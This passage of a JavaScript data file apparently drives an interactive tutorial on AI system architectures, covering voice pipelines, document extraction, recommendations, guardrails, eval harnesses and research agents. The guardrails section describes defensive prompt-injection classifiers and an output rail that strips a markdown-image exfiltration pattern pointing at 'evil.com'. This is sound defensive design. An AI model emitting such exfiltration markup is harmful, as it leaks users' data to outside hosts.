                    sub: "Chargeback + Kill Switch",
                    x: 488,
                    y: 324,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Streams signed token-usage and latency events asynchronously for department chargebacks and real-time spend anomaly kill switches.",
                    whyItIsHere:
                        "Prevents a leaked tenant key from burning $50k over a weekend before next-day vendor invoices arrive.",
                    numbers: "2.5 MB/s stream | Local WAL fallback"
                },
                {
                    id: "vllm",
                    icon: "gpu",
                    title: "Primary Self-Hosted Pool",
                    sub: "vLLM / SGLang • Sticky KV",
                    x: 732,
                    y: 84,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Primary GPU inference pool serving Llama/Qwen models with PagedAttention and warm Radix prefix caches.",
                    whyItIsHere:
                        "Cheapest per-token economics at sustained high traffic while keeping data inside the private VPC.",
                    numbers: "Prefix-sticky routing + queue spillover"
                },
                {
                    id: "cloud",
                    icon: "cloud",
                    title: "Managed Cloud Fallbacks",
                    sub: "Bedrock / Vertex Multi-Region",
                    x: 732,
                    y: 256,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Secondary cloud endpoints engaged automatically when the primary circuit breaker opens or GPU capacity saturates.",
                    whyItIsHere:
                        "Delivers 99.99% availability across vendors—shedding P2 batch jobs so P0 interactive users stay uninterrupted.",
                    numbers: "< 15s circuit trip | 5% HALF_OPEN canary"
                }
            ],
            edges: [
                { from: "apps", to: "gw", step: "1", label: "Virtual Key", kind: "sync" },
                { from: "gw", to: "redis", step: "2", label: "Reserve TPM", kind: "sync" },
                { from: "gw", to: "router", step: "3", label: "Eval Policy", kind: "sync" },
                { from: "router", to: "vllm", step: "4", label: "Prefix Hash", kind: "sync" },
                { from: "router", to: "cloud", step: "5", label: "Circuit OPEN", kind: "fallback" },
                { from: "gw", to: "kafka", step: "6", label: "Usage Event", kind: "async" },
                { from: "gw", to: "redis", step: "7", label: "Reconcile", kind: "async" }
            ]
        },

        "case-06-voice-ai": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Human conversation feels broken if pauses exceed ~800ms. Waiting for a full recording -> full transcription -> full LLM essay -> full audio file takes 4+ seconds! So this pipeline works like a real-time assembly line over UDP (WebRTC): it detects natural pauses, feeds the very first LLM sentence clause straight into streaming Text-to-Speech, and instantly flushes audio (<150ms) using a `turn_epoch` counter if you interrupt.",
            zones: [
                { label: "Caller & WebRTC Media Edge", x: 12, y: 18, w: 438, h: 404 },
                { label: "Speech Turn & Epoch Control", x: 468, y: 18, w: 222, h: 404 },
                { label: "Fast LLM & Streaming Audio", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "caller",
                    icon: "mic",
                    title: "Caller / Browser Audio",
                    sub: "Opus 24kHz • Browser AEC",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Captures microphone audio with Acoustic Echo Cancellation (AEC) so the AI's own speaker output doesn't falsely trigger interruptions.",
                    whyItIsHere:
                        "Full-duplex human conversation requires hearing and speaking simultaneously without echo loops.",
                    numbers: "32 kbps Opus | 40 ms uplink + jitter"
                },
                {
                    id: "vad",
                    icon: "telemetry",
                    title: "Silero VAD + EoT",
                    sub: "Speech & Pause Classifier",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Voice Activity Detection runs every 20ms to spot human speech; Semantic End-of-Turn (EoT) tells apart 'umm...' pauses from finished sentences.",
                    whyItIsHere:
                        "Prevents the AI from awkwardly cutting off users mid-thought while still reacting quickly when they truly finish.",
                    numbers: "180 ms EoT | >80 ms speech triggers Barge-In"
                },
                {
                    id: "sfu",
                    icon: "gateway",
                    title: "WebRTC Media SFU",
                    sub: "LiveKit UDP (No TCP Stalls)",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Routes real-time Opus audio packets over UDP (not TCP!) between caller and speech workers.",
                    whyItIsHere:
                        "TCP retransmissions freeze audio for 1–2 seconds on cellular packet loss; UDP drops a single 20ms frame cleanly.",
                    numbers: "10k live calls (~640 Mbps media)"
                },
                {
                    id: "asr",
                    icon: "document",
                    title: "Streaming ASR",
                    sub: "Incremental Transcript (60ms)",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Transcribes spoken audio continuously word-by-word *while* the user is still speaking, finalizing within ~60ms of silence.",
                    whyItIsHere:
                        "Running ASR in parallel with speech saves ~500ms compared to batch transcription after the user stops talking.",
                    numbers: "~60 ms finalization | ~20 L4 GPUs (w/ TTS)"
                },
                {
                    id: "orch",
                    icon: "orchestrator",
                    title: "Voice Epoch Controller",
                    sub: "turn_epoch++ Barge-In Cut",
                    x: 488,
                    y: 184,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Stamps every LLM/TTS chunk with a monotonic `turn_epoch`. On barge-in, increments `turn_epoch` to discard stale audio and logs only spoken chars.",
                    whyItIsHere:
                        "Crucial LLD detail: if the AI generated 200 chars but only spoke 42 before interruption, saving all 200 makes the AI think it said things you never heard!",
                    numbers: "< 150 ms Barge-In audio flush"
                },
                {
                    id: "llm",
                    icon: "gpu",
                    title: "Fast Spoken-Style LLM",
                    sub: "8B–14B • Clause Chunker",
                    x: 732,
                    y: 84,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Generates concise conversational replies (no Markdown tables or URLs!) and forwards the very first 8–12 token clause immediately.",
                    whyItIsHere:
                        "Waiting for an entire paragraph ruins latency; emitting clause #1 in 220ms keeps total voice-to-voice latency around ~660ms.",
                    numbers: "220 ms to 1st clause | ~18 H100s"
                },
                {
                    id: "tts",
                    icon: "mic",
                    title: "Streaming Clause TTS",
                    sub: "WebSocket -> PCM Audio",
                    x: 732,
                    y: 256,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Synthesizes natural speech frames starting from the very first comma/period clause and streams PCM/Opus chunks straight to WebRTC.",
                    whyItIsHere:
                        "Adds only ~120ms to Time-to-First-Audio-Byte, hitting the <800ms human conversational sweet spot.",
                    numbers: "120 ms TTFA | ~660 ms total voice latency"
                }
            ],
            edges: [
                { from: "caller", to: "sfu", step: "1", label: "WebRTC UDP", kind: "sync" },
                { from: "sfu", to: "vad", step: "2", label: "20ms Frames", kind: "sync" },
                { from: "sfu", to: "asr", step: "3", label: "Audio Stream", kind: "sync" },
                { from: "asr", to: "orch", step: "4", label: "EoT Ready", kind: "sync" },
                { from: "orch", to: "llm", step: "5", label: "Text Turn", kind: "sync" },
                { from: "llm", to: "tts", step: "6", label: "1st Clause", kind: "sync" },
                { from: "tts", to: "sfu", step: "7", label: "Audio Track", kind: "sync" },
                { from: "vad", to: "orch", step: "8", label: "BARGE_IN Cut", kind: "fallback" }
            ]
        },

        "case-07-multimodal-doc": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Sending every clean digital PDF receipt through an expensive Vision-Language Model (VLM) triples your cloud bill! This async pipeline separates interactive uploads from bulk batches, routes 75% of clean digital pages to cheap OCR + a small text LLM, escalates only messy/handwritten photos to a VLM, checks `line_items + tax == total` in plain code, and routes any math mismatch to a Human Reviewer.",
            zones: [
                { label: "Upload, Queue & Pre-Process", x: 12, y: 18, w: 438, h: 404 },
                { label: "Tiered AI Extraction", x: 468, y: 18, w: 222, h: 404 },
                { label: "Math Validation & Delivery", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "upload",
                    icon: "document",
                    title: "Client Upload -> S3",
                    sub: "Pre-Signed URL + SHA-256",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Uploads PDFs and crumpled receipt photos straight to object storage and hashes the file to deduplicate accidental double-uploads.",
                    whyItIsHere:
                        "Pre-signed URLs avoid streaming 50-page binaries through API servers, saving web tier memory.",
                    numbers: "500k pages/day (~25 pages/sec peak)"
                },
                {
                    id: "queue",
                    icon: "queue",
                    title: "Priority Kafka / SQS",
                    sub: "P0 Mobile vs P2 Bulk Batch",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Separates single interactive mobile receipts (<8s SLA) from 100k-page bulk tenant backfills into independent queues.",
                    whyItIsHere:
                        "Prevents one tenant uploading 100,000 archival PDFs from starving interactive users waiting on single receipts.",
                    numbers: "Single <8s p95 | 50p PDF <60s p95"
                },
                {
                    id: "prep",
                    icon: "code",
                    title: "Image Pre-Processor",
                    sub: "200 DPI • Deskew • Blur Gate",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Renders PDF pages to 200 DPI images, straightens tilted phone photos, and checks whether a clean native PDF text layer already exists.",
                    whyItIsHere:
                        "Routes clean digital documents to cheap Tier 1 extraction and messy scans to Tier 2 Vision models.",
                    numbers: "Blended cost ~$0.00273 / page"
                },
                {
                    id: "tier1",
                    icon: "tool",
                    title: "Tier 1: OCR + Small LLM",
                    sub: "75% Clean PDFs ($0.0008)",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Runs fast layout OCR (PaddleOCR/Textract) plus a small text LLM with Structured Outputs to emit typed invoice JSON.",
                    whyItIsHere:
                        "Handles 75% of standard invoices at 1/10th the cost and 2× the speed of Frontier Vision models.",
                    numbers: "75% traffic | ~$0.0008 / page"
                },
                {
                    id: "vlm",
                    icon: "brain",
                    title: "Tier 2: Vision LLM (VLM)",
                    sub: "25% Handwriting / Skewed",
                    x: 488,
                    y: 308,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Reads raw 1024×1024 image pixels directly for crumpled receipts, handwriting, stamps, and nested tables—returning values + bounding boxes.",
                    whyItIsHere:
                        "Traditional OCR scrambles messy visual layouts; VLMs recover accurately when Tier 1 confidence drops.",
                    numbers: "~1,700 vision+prompt tokens | $0.0085/p"
                },
                {
                    id: "validator",
                    icon: "eval",
                    title: "Arithmetic & Schema Check",
                    sub: "sum(items) + tax == total",
                    x: 732,
                    y: 184,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Runs deterministic math (`abs(sum(lines) + tax - total) <= 0.01`), date sanity, and field logprob confidence thresholds.",
                    whyItIsHere:
                        "LLMs are bad at judging their own accuracy in prose; deterministic math catches ~80% of subtle digit errors (e.g., `8` read as `3`).",
                    numbers: "99.4% accuracy post-check | Min conf 0.92"
                },
                {
                    id: "webhook",
                    icon: "gateway",
                    title: "Auto-STP Webhook",
                    sub: "88% Zero-Touch Export",
                    x: 732,
                    y: 52,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Automatically delivers verified JSON to the customer's ERP/accounting system when all math and confidence checks pass.",
                    whyItIsHere:
                        "Maximizes Straight-Through Processing (88%) without compromising financial ledger integrity.",
                    numbers: "88% STP automation rate"
                },
                {
                    id: "hitl",
                    icon: "user",
                    title: "HITL Bounding-Box UI",
                    sub: "12% Mismatch Human Review",
                    x: 732,
                    y: 316,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Displays flagged fields highlighted directly over the scanned receipt image for fast 5-second human verification and correction.",
                    whyItIsHere:
                        "Zero silent financial corruption—prefer a human glance over wrong payouts, and feed corrections back into weekly eval sets.",
                    numbers: "12% routed | Feeds golden eval dataset"
                }
            ],
            edges: [
                { from: "upload", to: "queue", step: "1", label: "S3 Event", kind: "async" },
                { from: "queue", to: "prep", step: "2", label: "Pop Job", kind: "async" },
                { from: "prep", to: "tier1", step: "3", label: "75% Clean", kind: "sync" },
                { from: "prep", to: "vlm", step: "4", label: "25% Hard", kind: "fallback" },
                { from: "tier1", to: "validator", step: "5", label: "JSON + Conf", kind: "sync" },
                { from: "vlm", to: "validator", step: "6", label: "JSON + BBox", kind: "sync" },
                { from: "validator", to: "webhook", step: "7", label: "Pass >=0.92", kind: "sync" },
                { from: "validator", to: "hitl", step: "8", label: "Math Fail", kind: "fallback" }
            ]
        },

        "case-08-semantic-recs": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "At 10,000 searches per second with a 110ms p99 deadline, you CANNOT run a generative LLM in the live search path! Instead, this engine uses a 3-stage funnel just like YouTube/Amazon: (1) a fast Two-Tower neural encoder + compressed vector/keyword search fetches ~300 candidates in 40ms, (2) a Feature Store hydrates live clicks/stock in 15ms, and (3) a lightweight Deep Ranker scores all 300 in 35ms.",
            zones: [
                { label: "Query Encoding & Live Stock", x: 12, y: 18, w: 438, h: 404 },
                { label: "Stage 1: Candidate Funnel", x: 468, y: 18, w: 222, h: 404 },
                { label: "Stage 2 & 3: Rank & Diversify", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "user",
                    icon: "user",
                    title: "Shopper Search / Feed",
                    sub: "Query + User + Price Filter",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Submits natural-intent product queries ('running shoes for heel pain under $120') or loads personalized recommendation feeds.",
                    whyItIsHere:
                        "Requires sub-110ms p99 responses across 50M products at 10,000 QPS.",
                    numbers: "10,000 QPS | p99 SLA < 110 ms"
                },
                {
                    id: "stock",
                    icon: "cache",
                    title: "Live Stock & Price Bitmap",
                    sub: "Redis Overlay (<60s Sync)",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Stores fast-changing inventory counts and flash-sale prices in an in-memory bitmap separate from immutable vector embeddings.",
                    whyItIsHere:
                        "Rebuilding HNSW vector graphs on every stock tick causes huge garbage-collection pauses; separating mutable stock keeps vector reads stable.",
                    numbers: "< 60s inventory freshness"
                },
                {
                    id: "tower",
                    icon: "gpu",
                    title: "Query / User Tower",
                    sub: "TensorRT 768-dim (12ms)",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "One half of a Two-Tower Bi-Encoder that converts the user's query + profile into a 768-float vector in the same space as catalog items.",
                    whyItIsHere:
                        "Item vectors are pre-computed offline, so online search only runs ONE tiny forward pass for the query.",
                    numbers: "12 ms GPU encode | InfoNCE contrastive loss"
                },
                {
                    id: "ann",
                    icon: "vector",
                    title: "IVF-PQ / DiskANN + BM25",
                    sub: "50M Items • 8 Shards (28ms)",
                    x: 488,
                    y: 112,
                    w: 184,
                    h: 70,
                    whatItDoes:
                        "Searches compressed vectors (IVF-PQ / SQ8 DiskANN) + BM25 keyword index + Collaborative Filtering in parallel to gather ~300 candidates.",
                    whyItIsHere:
                        "50M uncompressed vectors take ~210 GB RAM; IVF-PQ / SQ8 shrinks RAM 4×–12× while returning top 300 candidates in 28ms.",
                    numbers: "~38 GB SQ8 or ~12 GB PQ64 across 8 shards"
                },
                {
                    id: "fstore",
                    icon: "database",
                    title: "Real-Time Feature Store",
                    sub: "Redis / ScyllaDB (15ms)",
                    x: 488,
                    y: 280,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Hydrates real-time signals for those 300 items (item CTR, conversion rate, user's last-10-minute clicks) with a strict 20ms timeout.",
                    whyItIsHere:
                        "Vector similarity alone doesn't know if an item went viral 5 minutes ago or if the user just clicked boots twice.",
                    numbers: "15 ms fetch | Falls back to Stage 1 if >20ms"
                },
                {
                    id: "ranker",
                    icon: "brain",
                    title: "Deep Ranker (DCNv2 / GBDT)",
                    sub: "Score 300 Candidates (35ms)",
                    x: 732,
                    y: 112,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "A lightweight tabular/deep cross-network predicts exact `P(click)` and `P(purchase)` across all 300 hydrated candidates in one batch.",
                    whyItIsHere:
                        "Costs 1/100th of an LLM cross-encoder and finishes in 35ms instead of 1,000ms.",
                    numbers: "35 ms batched scoring (300 items)"
                },
                {
                    id: "mmr",
                    icon: "eval",
                    title: "MMR Diversity & Log",
                    sub: "Variety + Exploration (8ms)",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Applies Maximal Marginal Relevance (so top 24 isn't 24 identical shoes), reserves 10% cold-start exploration slots, and logs rankings.",
                    whyItIsHere:
                        "Prevents popularity feedback loops from starving brand-new products and records unbiased training data.",
                    numbers: "Total p99 ≈ 98 ms | 10% explore slots"
                }
            ],
            edges: [
                { from: "user", to: "tower", step: "1", label: "10k QPS", kind: "sync" },
                { from: "tower", to: "ann", step: "2", label: "768-d Vec", kind: "sync" },
                { from: "stock", to: "ann", step: "3", label: "Hard Filter", kind: "async" },
                { from: "ann", to: "ranker", step: "4", label: "300 Cands", kind: "sync" },
                { from: "fstore", to: "ranker", step: "5", label: "Live Feats", kind: "sync" },
                { from: "ranker", to: "mmr", step: "6", label: "Scored List", kind: "sync" },
                { from: "mmr", to: "user", step: "7", label: "98ms Top 24", kind: "fallback" }
            ]
        },

        "case-09-guardrails-pii": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Running a second big LLM just to check safety doubles your cost and adds 800ms of lag. Instead, this security sidecar runs *in parallel* with RAG search in under 35ms: fast Rust rules + tiny ONNX classifiers block prompt injections, swap real emails/cards for `<EMAIL_1>` stored in a 5-minute encrypted Redis vault, and use a 24-character lookahead buffer to seamlessly restore real names while streaming back.",
            zones: [
                { label: "Gateway & Tier 1/2 Input Rails (<35ms)", x: 12, y: 18, w: 438, h: 404 },
                { label: "PII Vault & External LLM", x: 468, y: 18, w: 222, h: 404 },
                { label: "Streaming Output Rail & Audit", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "gw",
                    icon: "gateway",
                    title: "LLM Gateway Caller",
                    sub: "gRPC Parallel Sidecar",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Invokes the Guardrail Sidecar concurrently alongside RAG retrieval so safety scanning adds ~0ms net wait to TTFT.",
                    whyItIsHere:
                        "Running security checks sequentially after RAG slows down every user response unnecessarily.",
                    numbers: "8,000 Peak RPS | Input p95 < 35 ms"
                },
                {
                    id: "tier1",
                    icon: "shield",
                    title: "Tier 1: Rust Regex & Norm",
                    sub: "NFKC • Luhn • Secrets (<2ms)",
                    x: 256,
                    y: 84,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Strips invisible zero-width Unicode tricks, decodes Base64 obfuscation, validates credit card Luhn checksums, and catches API keys.",
                    whyItIsHere:
                        "Deterministic rules run in <2ms on CPU and defeat character-smuggling attacks before ML models see the text.",
                    numbers: "~0.8 ms CPU | Zero GPU needed"
                },
                {
                    id: "tier2",
                    icon: "brain",
                    title: "Tier 2: ONNX / TensorRT L4",
                    sub: "DeBERTa Injection + NER",
                    x: 256,
                    y: 264,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Batched 100M–400M parameter classifiers on L4 GPUs score Prompt Injection, Toxicity, and Named Entity PII spans in parallel.",
                    whyItIsHere:
                        "Micro-batching (batch=16, max wait 4ms) achieves >=99.2% PII recall at 1/50th the cost of calling a Frontier LLM.",
                    numbers: "~15–25 ms on 22× L4 GPUs | <0.8% false block"
                },
                {
                    id: "vault",
                    icon: "lock",
                    title: "Encrypted Redis PII Vault",
                    sub: "AES-256-GCM Map (5m TTL)",
                    x: 488,
                    y: 84,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Stores the temporary reversible mapping (`<EMAIL_1> <-> raj@acme.com`) encrypted per request and auto-deletes after 5 minutes.",
                    whyItIsHere:
                        "External LLM vendors only ever see `<EMAIL_1>`, satisfying GDPR/HIPAA/SOC2 while still giving authorized users complete answers.",
                    numbers: "3.6 GB RAM for 2.4M active vaults"
                },
                {
                    id: "llm",
                    icon: "cloud",
                    title: "Upstream / Cloud LLM",
                    sub: "Receives Sanitized Prompt",
                    x: 488,
                    y: 264,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Processes the safe, tokenized prompt (`Check invoice for <PERSON_1>`) and streams tokens back without ever touching real PII.",
                    whyItIsHere:
                        "Zero sensitive customer secrets leak into third-party model logs or vendor training pipelines.",
                    numbers: "Fail-closed for finance/healthcare paths"
                },
                {
                    id: "out_rail",
                    icon: "eval",
                    title: "Streaming Lookahead Rail",
                    sub: "24-Char Buffer + Detokenize",
                    x: 732,
                    y: 120,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Holds a tiny 24-char sliding window so split chunks like `<EMA` + `IL_1>` reassemble cleanly, restores PII, and scans sentences for leaks.",
                    whyItIsHere:
                        "Waiting until the end of the entire reply ruins streaming UX (8s lag); sentence + lookahead scanning catches leaks in real time.",
                    numbers: "< 3 ms per flush | Strips `![img](evil.com)`"
                },
                {
                    id: "audit",
                    icon: "telemetry",
                    title: "Tamper-Evident Audit Log",
                    sub: "Hashed Decisions (SOC2)",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Records `ALLOW / REDACT / BLOCK`, matched rule IDs, and cryptographic hashes—never storing plaintext PII in logs.",
                    whyItIsHere:
                        "Proves regulatory compliance to security auditors without creating a second unencrypted PII leak inside log files.",
                    numbers: "Immutable append-only compliance log"
                }
            ],
            edges: [
                { from: "gw", to: "tier1", step: "1", label: "Normalize", kind: "sync" },
                { from: "tier1", to: "tier2", step: "2", label: "Batch=16", kind: "sync" },
                { from: "tier2", to: "vault", step: "3", label: "Mask PII", kind: "sync" },
                { from: "tier2", to: "llm", step: "4", label: "<PERSON_1>", kind: "sync" },
                { from: "llm", to: "out_rail", step: "5", label: "SSE Stream", kind: "sync" },
                { from: "vault", to: "out_rail", step: "6", label: "Unmask", kind: "sync" },
                { from: "out_rail", to: "gw", step: "7", label: "Safe Stream", kind: "fallback" },
                { from: "out_rail", to: "audit", step: "8", label: "Log Hash", kind: "async" }
            ]
        },

        "case-10-eval-harness": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "Changing one sentence in a prompt can silently break 10 other edge cases. So AI teams build an automated grading factory just like unit tests: on every Pull Request, 50 parallel workers run 500 golden + hacker red-team tests (using mocked write tools so CI never sends real refunds!), score them with code checks plus a bias-free Judge LLM, and also sample 2% of live production traces to catch drift.",
            zones: [
                { label: "Triggers & Datasets", x: 12, y: 18, w: 438, h: 404 },
                { label: "Two-Layer Grading Funnel", x: 468, y: 18, w: 222, h: 404 },
                { label: "Release Gate & Drift Loop", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "pr",
                    icon: "code",
                    title: "Git PR / Prompt Change",
                    sub: "prompt_sha + Pinned Model",
                    x: 24,
                    y: 52,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Triggers the CI eval suite whenever an engineer modifies a prompt template, RAG chunk size, tool schema, or model snapshot.",
                    whyItIsHere:
                        "Replaces 'looks good to me on 3 manual tests' with statistical regression proof before merging.",
                    numbers: "40 PRs/day | < 4 min feedback loop"
                },
                {
                    id: "golden",
                    icon: "database",
                    title: "Golden & Red-Team Set",
                    sub: "500 Versioned Test Cases",
                    x: 24,
                    y: 280,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Stores curated slices (Happy Path, Unanswerable Abstention, Multi-Hop RAG, Adversarial Jailbreaks) plus a hidden Holdout set.",
                    whyItIsHere:
                        "The hidden Holdout set stops engineers from overfitting prompts solely to pass visible test cases ('teaching to the test').",
                    numbers: "~$6.83 compute per 500-case PR"
                },
                {
                    id: "runner",
                    icon: "orchestrator",
                    title: "CI Eval Fan-Out",
                    sub: "50 Workers • Mocked Tools",
                    x: 256,
                    y: 120,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Runs all 500 cases in parallel (~60s) using isolated non-prod Eval API keys and recorded mock fixtures for mutating tools.",
                    whyItIsHere:
                        "Isolated API keys guarantee CI test bursts never rate-limit live customer traffic, and mocked tools prevent accidental test refunds.",
                    numbers: "50 concurrent workers | ~60s execution"
                },
                {
                    id: "prod",
                    icon: "telemetry",
                    title: "Prod Trace Sampler",
                    sub: "2% Random + 100% Thumbs↓",
                    x: 256,
                    y: 316,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Asynchronously samples live production OTel traces from Kafka to monitor real-world quality continuously.",
                    whyItIsHere:
                        "Offline benchmarks cannot predict brand-new user queries or broken data connectors in production.",
                    numbers: "100% get $0 checks; 30k/day judged"
                },
                {
                    id: "det",
                    icon: "eval",
                    title: "Layer 1: Code Assertions",
                    sub: "JSON • Tools • Citations • SLA",
                    x: 488,
                    y: 120,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Runs fast, free deterministic checks: valid JSON schema, exact tool called, latency < SLA, and whether cited IDs exist.",
                    whyItIsHere:
                        "Catches obvious structural bugs in milliseconds at zero LLM token cost before invoking the Judge LLM.",
                    numbers: "$0 cost | >= 99.5% JSON pass floor"
                },
                {
                    id: "judge",
                    icon: "brain",
                    title: "Layer 2: Calibrated Judge",
                    sub: "1–5 Rubric • Position Swap",
                    x: 488,
                    y: 280,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Stronger Judge LLM scores outputs twice in swapped A/B positions against narrow 1–5 rubrics for Faithfulness and Policy.",
                    whyItIsHere:
                        "Judge LLMs bias toward whichever option is listed first ('Position Bias'); double-swapping proves real wins.",
                    numbers: "Cohen's Kappa >= 0.82 vs humans"
                },
                {
                    id: "gate",
                    icon: "shield",
                    title: "CI Statistical Merge Gate",
                    sub: "Bootstrap p-val (Block >2%)",
                    x: 732,
                    y: 120,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Compares Candidate vs. Main branch confidence intervals and blocks PR merge if Faithfulness drops >2% or any Red-Team attack wins.",
                    whyItIsHere:
                        "Prevents subtle regressions and security bypasses from ever reaching production.",
                    numbers: "Blocks < 97% Tool Accuracy"
                },
                {
                    id: "alerts",
                    icon: "alert",
                    title: "Drift Alert & Promotion",
                    sub: "Slack Alert -> Add to Golden",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Watches 7-day rolling Faithfulness averages, pages Slack on drops, and lets engineers promote bad prod traces into Golden tests in 1 click.",
                    whyItIsHere:
                        "Closes the flywheel: every production failure becomes tomorrow's permanent regression test.",
                    numbers: "Monthly calibration vs 100 human labels"
                }
            ],
            edges: [
                { from: "pr", to: "runner", step: "1", label: "Trigger CI", kind: "sync" },
                { from: "golden", to: "runner", step: "2", label: "500 Cases", kind: "sync" },
                { from: "runner", to: "det", step: "3", label: "Run Checks", kind: "sync" },
                { from: "det", to: "judge", step: "4", label: "Grade Rubric", kind: "sync" },
                { from: "judge", to: "gate", step: "5", label: "Pass/Block", kind: "sync" },
                { from: "prod", to: "judge", step: "6", label: "2% Sample", kind: "async" },
                { from: "judge", to: "alerts", step: "7", label: "7d Drift", kind: "async" },
                { from: "alerts", to: "golden", step: "8", label: "Promote Bug", kind: "fallback" }
            ]
        },

        "case-11-deep-research": {
            viewBox: "0 0 960 440",
            gradWalkthrough:
                "A 5-minute multi-agent research run cannot live inside a normal web request—if Kubernetes restarts a pod, all progress disappears. So a Durable Workflow Engine (Temporal) saves a task DAG to disk, shares an atomic Redis dollar cap across up to 8 isolated sub-agents, compresses messy 40k-token web scrapes into tiny structured Evidence Cards, and verifies every citation before delivery.",
            zones: [
                { label: "Async API, Durable Plan & Budget", x: 12, y: 18, w: 438, h: 404 },
                { label: "Isolated Parallel Research Swarm", x: 468, y: 18, w: 222, h: 404 },
                { label: "Synthesis & Citation Audit", x: 708, y: 18, w: 240, h: 404 }
            ],
            nodes: [
                {
                    id: "user",
                    icon: "user",
                    title: "Research Brief + SSE",
                    sub: "Async job_id • Live Progress",
                    x: 24,
                    y: 184,
                    w: 174,
                    h: 68,
                    whatItDoes:
                        "Submits an open-ended research prompt, receives an immediate `job_id`, and watches live status updates ('Checking 14 filings...').",
                    whyItIsHere:
                        "2–6 minute tasks would time out normal HTTP requests; async SSE lets users pause, cancel, or close and reopen tabs.",
                    numbers: "2–6 min DAG | 180 peak concurrent jobs"
                },
                {
                    id: "budget",
                    icon: "lock",
                    title: "Atomic Redis Dollar Pool",
                    sub: "Hard Cap $1.50 (DECRBY)",
                    x: 256,
                    y: 52,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Tracks a single shared micro-dollar balance (`remaining_micro_usd`) decremented atomically before every sub-agent LLM call.",
                    whyItIsHere:
                        "Parallel agents can easily enter rabbit holes and burn $20; hitting 85% budget cleanly skips Follow-Up Round 2 and synthesizes.",
                    numbers: "Avg ~$0.95/report | Hard kill $1.50"
                },
                {
                    id: "planner",
                    icon: "orchestrator",
                    title: "Lead Planner (Temporal)",
                    sub: "4–8 Sub-Questions DAG",
                    x: 256,
                    y: 184,
                    w: 180,
                    h: 68,
                    whatItDoes:
                        "Frontier model decomposes the brief into orthogonal sub-questions and persists the workflow DAG in Temporal/Postgres.",
                    whyItIsHere:
                        "Durable execution survives pod crashes or 429 rate limits, resuming from the exact failed subtask without losing completed work.",
                    numbers: "Max nesting depth = 1 (no runaway trees)"
                },
                {
                    id: "scrape",
                    icon: "globe",
                    title: "Search + Single-Flight Cache",
                    sub: "Deduplicated URL Scraper",
                    x: 488,
                    y: 52,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Uses a Redis single-flight lock and SHA-256 URL cache so if 4 sub-agents request the same PDF, it is fetched and parsed only once.",
                    whyItIsHere:
                        "Saves scrape API fees, avoids duplicate bandwidth, and immediately flags CAPTCHA/paywalled sites so agents pivot.",
                    numbers: "~25 searches + ~40 fetches / job"
                },
                {
                    id: "workers",
                    icon: "gpu",
                    title: "Parallel Sub-Agents (<=8)",
                    sub: "Isolated Context Windows",
                    x: 488,
                    y: 184,
                    w: 184,
                    h: 68,
                    whatItDoes:
                        "Up to 8 mid-tier specialist agents research independent sub-questions concurrently, each in its own clean prompt window.",
                    whyItIsHere:
                        "Context isolation stops Agent A's irrelevant web scrapes from distracting Agent B, while parallelism cuts wall time 5×.",
                    numbers: "Max 2 rounds (Round 1 + Gap Follow-up)"
                },
                {
                    id: "cards",
                    icon: "document",
                    title: "Structured Evidence Cards",
                    sub: "Claim + Quote + URL (20× Less)",
                    x: 488,
                    y: 320,
